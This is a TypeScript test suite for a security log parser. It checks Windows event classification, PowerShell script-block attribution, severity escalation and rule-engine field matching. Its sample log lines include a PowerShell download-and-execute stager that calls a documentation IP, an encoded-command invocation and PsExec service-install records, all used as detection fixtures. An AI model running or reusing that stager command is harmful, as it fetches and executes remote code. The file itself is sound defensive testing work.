/**
 * B43 audit — the Windows / parser / normalizer findings stay closed.
 *
 * This suite exists because the B43 round proved twice that the shipped test
 * corpus cannot see these defects. The 3,153-line real-vendor corpus contains
 * no Service Control Manager record, no Windows Filtering Platform record, no
 * no-EventData Windows event and no Event-Viewer rendered text, so the first
 * fix for "a non-Windows line containing EventID=4624 is claimed as Windows
 * telemetry" shipped green while silently rejecting genuine Windows telemetry
 * in six families — and the corpus diff over all 3,153 lines showed exactly one
 * changed assignment. Every assertion below is therefore a line the corpus does
 * not hold, asserted in BOTH directions: what must be claimed and what must not.
 *
 * WIN-P1  Event-ID tokens are not a source classifier. parseWindowsEventLog AND
 *         the eight Windows specialists dispatched from logParsers.ts both
 *         require real Windows provenance, and both still claim SCM, WFP,
 *         no-EventData, Sysmon, rendered-text and namespace-prefixed WEC XML.
 * WIN-P2  PowerShell 4104 attributes the script block to the principal in the
 *         <System> envelope (<Security UserID="S-1-5-…"/>), which is the only
 *         place a real 4104 carries one.
 * WIN-P3  Structured Windows selectors are addressable from a rule condition,
 *         so a rule can key on eventId/logonType instead of on whichever
 *         message rendering the transport happened to produce.
 *
 * Run: npx tsx tests/b43-audit-findings.test.ts
 *      (the rule-engine section needs DATABASE_URL and skips without it)
 */
import { readFileSync } from "fs";
import { parseLogLine } from "../server/logParsers";
import { WIN_PROVENANCE } from "../server/parsers/pack01-cef";

let passed = 0, failed = 0;
const fails: string[] = [];
function ok(cond: boolean, label: string) {
  if (cond) { passed++; console.log(`  ✅ ${label}`); }
  else { failed++; fails.push(label); console.log(`  ❌ ${label}`); }
}

const isWindows = (r: any) =>
  !!r && (/^(win|windows|sysmon|parseWin)/i.test(String(r.parserUsed ?? "")) ||
          /^(win|windows|sysmon)/i.test(String(r.source ?? "")));

console.log("=== WIN-P1a: genuine Windows telemetry the corpus cannot see is still claimed ===");
{
  const claim: Array<[string, string]> = [
    // Service Control Manager. Provider is literally "Service Control Manager",
    // NOT Microsoft-Windows-*, and its EventData names are its own. 7045 is
    // PsExec / Cobalt Strike service-install persistence (T1543.003); 7040 with
    // param2=disabled on WinDefend is the canonical "attacker turned Defender off".
    ["SCM 7040 WinDefend disabled", `<14>Aug 18 10:00:00 WINSRV01 EventID=7040 param1=Windows Defender Antivirus Service param2=disabled param3=auto start param4=WinDefend Service Control Manager`],
    ["SCM 7045 service install (rendered)", `<14>Aug 18 10:00:00 WINSRV01 Event ID 7045 A service was installed in the system. Service Name: PSEXESVC Service File Name: %SystemRoot%\\PSEXESVC.exe Service Type: user mode service Service Start Type: demand start Service Account: LocalSystem`],
    ["SCM 7045 service install (ImagePath kv)", `<14>Aug 18 10:00:00 WINSRV01 EventID=7045 ServiceName=PSEXESVC ImagePath=%SystemRoot%\\PSEXESVC.exe StartType=demand AccountName=LocalSystem`],
    ["SCM 7036 service stopped", `<14>Aug 18 10:00:00 WINSRV01 EventID=7036 Service Control Manager param1=Windows Event Log param2=stopped`],
    // Windows Filtering Platform. This schema has NO Subject*/Target* field at
    // all — the layer/filter names are its only provenance. 5156 is the
    // outbound connection a beacon produces.
    ["WFP 5156 beacon egress", `<14>Aug 18 10:00:00 WIN10 EventID=5156 ProcessID=4152 Application=\\device\\harddiskvolume2\\users\\jdoe\\appdata\\local\\temp\\beacon.exe Direction=%%14593 SourceAddress=10.1.1.5 SourcePort=51422 DestAddress=203.0.113.9 DestPort=443 Protocol=6 FilterRTID=71234 LayerName=%%14611 LayerRTID=48`],
    // `CommandLine` is the real <Data Name=> for 4688 and Sysmon 1;
    // `ProcessCommandLine` is the Defender advanced-hunting column and appears
    // in no Windows event line.
    ["Sysmon 1 encoded PowerShell", `<13>Aug 18 10:00:00 WIN10 EventID=1 Image=C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe CommandLine="powershell -enc SQBFAFgA" User=CORP\\jdoe`],
    // Events with NO EventData whatsoever: the telemetry-integrity alarms an
    // attacker's actions produce. Windows' own message text is the only
    // provenance they have.
    ["1100 logging service shut down", `<13>Aug 18 10:00:00 WIN10 EventID=1100 The event logging service has shut down.`],
    ["4612 audit queue exhausted", `<13>Aug 18 10:00:00 WIN10 EventID=4612 Internal resources allocated for the queuing of audit messages have been exhausted, leading to the loss of some audits.`],
    ["6281 code integrity failure", `<11>Aug 18 10:00:00 WIN10 EventID=6281 Code Integrity determined that the page hashes of an image file are not valid. File Name: \\Device\\HarddiskVolume2\\Windows\\Temp\\payload.dll`],
    ["4608 Windows starting up", `<13>Aug 18 10:00:00 WIN10 EventID=4608 Windows is starting up.`],
    // Event Viewer / EVTX-to-text rendering: a fixed Microsoft-authored sentence
    // plus spaced labels. Seven of these regressed to `raw` when the provenance
    // list was built only from camelCase EventData names.
    ["4625 rendered failed logon", `Event ID: 4625 An account failed to log on. Account Name: svc_backup Failure Reason: Unknown user name or bad password Status: 0xC000006D`],
    ["4740 rendered lockout", `Event ID: 4740 A user account was locked out. Account Name: jdoe Caller Computer Name: WS07`],
    ["Defender 1116 malware detected", `Event ID: 1116 Microsoft Defender Antivirus has detected malware. Name: Trojan:Win32/Emotet Path: C:\\Users\\jdoe\\a.exe`],
    ["4672 special privileges", `Event ID: 4672 Special privileges assigned to new logon. Account Name: Administrator Privileges: SeDebugPrivilege`],
    ["4776 NTLM credential validation", `Event ID: 4776 The computer attempted to validate the credentials for an account. Logon Account: jdoe Source Workstation: WS09 Error Code: 0xC000006A`],
    ["5140 network share access", `Event ID: 5140 A network share object was accessed. Account Name: jdoe Share Name: \\\\*\\ADMIN$ Source Address: 10.0.0.9`],
    ["4688 rendered process create", `Event ID: 4688 A new process has been created. Account Name: jdoe New Process Name: C:\\Windows\\System32\\cmd.exe`],
    // A syslog-wrapped rendering was worse than dropped: it was re-sourced to
    // "Security" at level info.
    ["4625 syslog-wrapped rendering", `Jan 15 10:22:33 dc01 Security: Event ID: 4625 An account failed to log on. Account Name: svc_backup Failure Reason: Unknown user name or bad password`],
    // WS-Man / WEC collector tiers namespace-prefix every element, and
    // System-channel events carry the EventID qualifier attribute. Both are
    // ordinary Windows output that previously yielded no event id at all.
    ["WEC namespace-prefixed XML", `<e:Event xmlns:e='http://schemas.microsoft.com/win/2004/08/events/event'><e:System><e:Provider Name='Microsoft-Windows-Security-Auditing'/><e:EventID>4625</e:EventID><e:Computer>DC01</e:Computer></e:System></e:Event>`],
    ["EventID with Qualifiers attribute", `<Event xmlns='http://schemas.microsoft.com/win/2004/08/events/event'><System><Provider Name='Service Control Manager'/><EventID Qualifiers='16384'>7045</EventID><Channel>System</Channel><Computer>WINSRV01</Computer></System><EventData><Data Name='ServiceName'>EvilSvc</Data><Data Name='ImagePath'>C:\\Windows\\Temp\\a.exe</Data></EventData></Event>`],
  ];
  for (const [name, line] of claim) ok(isWindows(parseLogLine(line)), `claimed as Windows: ${name}`);
}

console.log("\n=== WIN-P1b: an Event-ID token alone never classifies a record as Windows ===");
{
  // Each of these was claimed once. The first three were claimed by
  // parseWindowsEventLog; the rest survived the first fix by routing to the
  // eight specialists logParsers.ts dispatches on a bare Event-ID token —
  // different parser label, identical Windows semantics.
  const reject: Array<[string, string]> = [
    ["custom-app EventID=4624", `2026-03-30T10:07:00Z custom-app EventID=4624 session successfully opened for tenant Acme`],
    ["linux-service Event ID 4688", `2026-03-30T10:07:01Z linux-service Event ID 4688 worker completed job 4688`],
    ["network-appliance EventID:4740", `2026-03-30T10:07:02Z network-appliance EventID:4740 port state changed`],
    ["iot-gateway EventID=4688", `2026-03-30T10:07:03Z iot-gateway EventID=4688 worker restarted after watchdog timeout`],
    ["axis-camera EventID:4672", `2026-03-30T10:07:04Z axis-camera EventID:4672 motion detector privilege escalated to admin profile`],
    ["mqtt-broker EventID=5145", `2026-03-30T10:07:05Z mqtt-broker EventID=5145 topic share subscription refused`],
    ["radius-proxy EventID=4771", `2026-03-30T10:07:06Z radius-proxy EventID=4771 pre-shared key mismatch for supplicant`],
    ["wireless AP EventID=5156", `2026-03-30T10:07:07Z ap-lobby EventID=5156 Channel=6 radio state changed`],
  ];
  for (const [name, line] of reject) ok(!isWindows(parseLogLine(line)), `refused, not Windows: ${name}`);

  // The gate is shared, not duplicated: logParsers.ts imports the same regex
  // rather than growing a second, drifting definition.
  const src = readFileSync(new URL("../server/logParsers.ts", import.meta.url), "utf8");
  ok(/WIN_PROVENANCE/.test(src), "the Windows specialist dispatch block uses the shared WIN_PROVENANCE gate");
  ok(WIN_PROVENANCE.test("<Data Name='ServiceName'>x</Data>") && !WIN_PROVENANCE.test("EventID=4624 tenant Acme"),
    "WIN_PROVENANCE itself accepts Windows EventData and rejects a bare Event-ID line");
}

console.log("\n=== WIN-P2: PowerShell 4104 reads the principal from the <System> envelope ===");
{
  // A real 4104 has NO user in EventData — its <Data Name=> set is exactly
  // MessageNumber / MessageTotal / ScriptBlockText / ScriptBlockId / Path. The
  // principal lives in <Security UserID="S-1-5-…"/>. Reading only the EventData
  // names attributed every genuine XML script block to nobody.
  const xml4104 = `<Event xmlns='http://schemas.microsoft.com/win/2004/08/events/event'><System><Provider Name='Microsoft-Windows-PowerShell' Guid='{A0C1853B-5C40-4B15-8766-3CF1C58F985A}'/><EventID>4104</EventID><Channel>Microsoft-Windows-PowerShell/Operational</Channel><Computer>WS07.corp.local</Computer><Security UserID='S-1-5-21-1004336348-1177238915-682003330-1103'/></System><EventData><Data Name='MessageNumber'>1</Data><Data Name='MessageTotal'>1</Data><Data Name='ScriptBlockText'>IEX (New-Object Net.WebClient).DownloadString('http://203.0.113.5/payload.ps1')</Data><Data Name='ScriptBlockId'>d1b0…</Data><Data Name='Path'></Data></EventData></Event>`;
  const r: any = parseLogLine(xml4104);
  ok(!!r && /S-1-5-21-1004336348-1177238915-682003330-1103/.test(String(r.user ?? "")),
    "the 4104 SID from <Security UserID=> becomes the record's principal");
  ok(!!r && !/^\?*$/.test(String(r.user ?? "?")), "a genuine 4104 is no longer attributed to nobody");
}

console.log("\n=== WIN-P4: PowerShell severity comes from the script, not from the capture boundary ===");
{
  // The key=value capture runs to end of line whenever a trailing field has a
  // spaced value — and `HostApplication`, which is IN the boundary list, always
  // does, because its value is a full command line. `isSuspicious` therefore read
  // the HOST command line instead of the script, and `-ExecutionPolicy Bypass
  // -NonInteractive` is the host command line of essentially every scheduled
  // PowerShell job on Windows. That escalated benign estate-wide telemetry to
  // `error`. Both directions are pinned: benign must not escalate, and a genuine
  // stager must still reach `error` with its indicator intact.
  const lvl: Array<[string, string, string]> = [
    ["benign block, Bypass in the host tail", `<13>Aug 18 10:00:00 WS07 PowerShell EventID=4104 ScriptBlockText=Get-Service -Name Spooler HostApplication=C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe -NoProfile -ExecutionPolicy Bypass -File C:\\ops\\health.ps1`, "warn"],
    ["benign 600, Bypass in the host tail", `<13>Aug 18 10:00:00 WS07 PowerShell EventID=600 ScriptBlockText=Get-Date HostApplication=powershell.exe -NoProfile -ExecutionPolicy Bypass -File C:\\ops\\x.ps1`, "info"],
    ["benign 4103, Bypass in the host tail", `<13>Aug 18 10:00:00 WS07 PowerShell EventID=4103 ScriptBlockText=Get-ChildItem C:\\temp HostApplication=powershell.exe -NonInteractive -ExecutionPolicy Bypass`, "info"],
    ["stager past a semicolon still escalates", `<13>Aug 18 10:00:00 WS07 PowerShell EventID=4104 ScriptBlockText=$ErrorActionPreference='SilentlyContinue'; IEX (New-Object Net.WebClient).DownloadString('http://203.0.113.5/payload.ps1') UserName=CORP\\jdoe`, "error"],
    ["encoded command still escalates", `<13>Aug 18 10:00:00 WS07 PowerShell EventID=4104 ScriptBlockText=powershell -encodedcommand SQBFAFgA UserName=CORP\\jdoe`, "error"],
    ["plain block with no tail", `<13>Aug 18 10:00:00 WS07 PowerShell EventID=4104 ScriptBlockText=Get-Process`, "warn"],
  ];
  for (const [name, line, want] of lvl) {
    const r: any = parseLogLine(line);
    ok(r?.level === want, `${name} -> level ${want} (got ${r?.level})`);
  }
  // The indicator must survive the change that fixed the level.
  const stager: any = parseLogLine(`<13>Aug 18 10:00:00 WS07 PowerShell EventID=4104 ScriptBlockText=$ErrorActionPreference='SilentlyContinue'; IEX (New-Object Net.WebClient).DownloadString('http://203.0.113.5/payload.ps1') UserName=CORP\\jdoe`);
  ok(Array.isArray(stager?.iocs) && stager.iocs.includes("url:http://203.0.113.5/payload.ps1"),
    "the stager's full URL is still extracted, untruncated");
}

console.log("\n=== WIN-P3: structured Windows selectors are addressable from a rule condition ===");
if (!process.env.DATABASE_URL) {
  console.log("  ⚠️  DATABASE_URL not set — skipping the rule-engine section.");
} else {
  const { compileRule, buildLowerCache } = await import("../server/realtimePipeline");
  const mk = (extra: any) => ({ tenantId: "t1", source: "windows", level: "info", category: "authentication", message: "", rawLine: "", ...extra });
  // One logical event, three transports, three different rendered messages —
  // which is exactly why 76 Windows-shaped rule conditions matching
  // `field: "message"` produced transport-dependent decisions.
  const XML = mk({ message: "[EventID 4624] Account successfully logged on", normalizedPayload: { winlog: { event_id: "4624", logon_type: "10" } } });
  const WLB = mk({ message: "Winlogbeat: user logged on", normalizedPayload: { winlog: { event_id: "4624", logon_type: "10" } } });
  const NXL = mk({ message: "NXLog 4624 logon", rawPayload: { event_id: "4624", logon_type: "10" } });
  const OTH = mk({ message: "unrelated", normalizedPayload: { winlog: { event_id: "4688" } } });
  const fire = (cond: any, log: any) => compileRule({ id: "b43", tenantId: "t1", conditions: [cond] })(log, buildLowerCache(log));

  const eq4624 = { field: "eventId", operator: "equals", value: "4624" };
  ok(fire(eq4624, XML) && fire(eq4624, WLB) && fire(eq4624, NXL),
    "eventId resolves identically across native XML, Winlogbeat and NXLog");
  ok(!fire(eq4624, OTH), "eventId still discriminates — a 4688 does not satisfy a 4624 selector");
  ok(fire({ field: "logonType", operator: "equals", value: "10" }, XML), "logonType (RDP) is addressable");
  ok(fire({ field: "event_id", operator: "equals", value: "4624" }, XML), "the snake_case spelling resolves to the same value");
  ok(fire({ field: "eventId", operator: "in", value: "4624,4625" }, WLB), "value-list operators resolve the payload too");
  ok(fire({ field: "eventId", operator: "exists", value: "" }, NXL), "exists sees a payload-only field");
  ok(fire({ field: "eventId", operator: "gte", value: "4600" }, XML), "numeric operators resolve the payload too");
  // Monotonicity: an UNTRUSTED tier must never SATISFY a negation. An attacker who
  // can get a vendor label into a log line must not be able to suppress an alert
  // with it.
  //
  // This assertion used to read "negations keep the narrow read" and used the
  // NORMALIZED payload as its suppression vector. V88-003 deliberately moved that
  // boundary, with the reasoning recorded at resolveTrustedEntryField(): the split
  // is by TIER, not by polarity. Which normalized path a value lands at is chosen
  // by the PARSER, so the catalogued normalized tree serves both polarities;
  // rawPayload and labels are a residual sweep of whatever the LINE contained, so
  // they serve positives only. Keeping negations narrow everywhere had its own
  // harm — `eventId not_equals 4625` was satisfied by the very value it excluded,
  // a suppression that cannot suppress.
  //
  // The property this test exists for is unchanged and is asserted below at the
  // tier that actually carries the risk. The old form was left failing for some
  // time because this file is not wired into CI (v91).
  ok(!fire({ field: "eventId", operator: "not_equals", value: "4624" }, XML),
    "a negation reads the catalogued normalized tree — the parser chose that path, so an exclusion on it excludes");
  ok(fire({ field: "eventId", operator: "not_equals", value: "4624" }, NXL),
    "…but rawPayload cannot satisfy a negation: line-supplied content must never SUPPRESS an alert");
  ok(fire({ field: "eventId", operator: "not_equals", value: "4624" },
           mk({ message: "syslog line", labels: { event_id: "4624" } })),
    "…and neither can the labels sweep, for the same reason");
  ok(fire({ field: "eventId", operator: "not_equals", value: "4624" }, mk({ message: "unrelated" })),
    "…and an absent field satisfies an exclusion rather than dropping the row");
  ok(fire({ field: "message", operator: "regex", value: "EventID 4624", regex: /EventID 4624/i }, XML) &&
     fire({ field: "level", operator: "equals", value: "info" }, XML),
    "message- and column-keyed conditions are unchanged");
}

console.log(`\n${passed} passed, ${failed} failed`);
if (failed) { console.log("\nFailures:"); for (const f of fails) console.log("  - " + f); process.exit(1); }
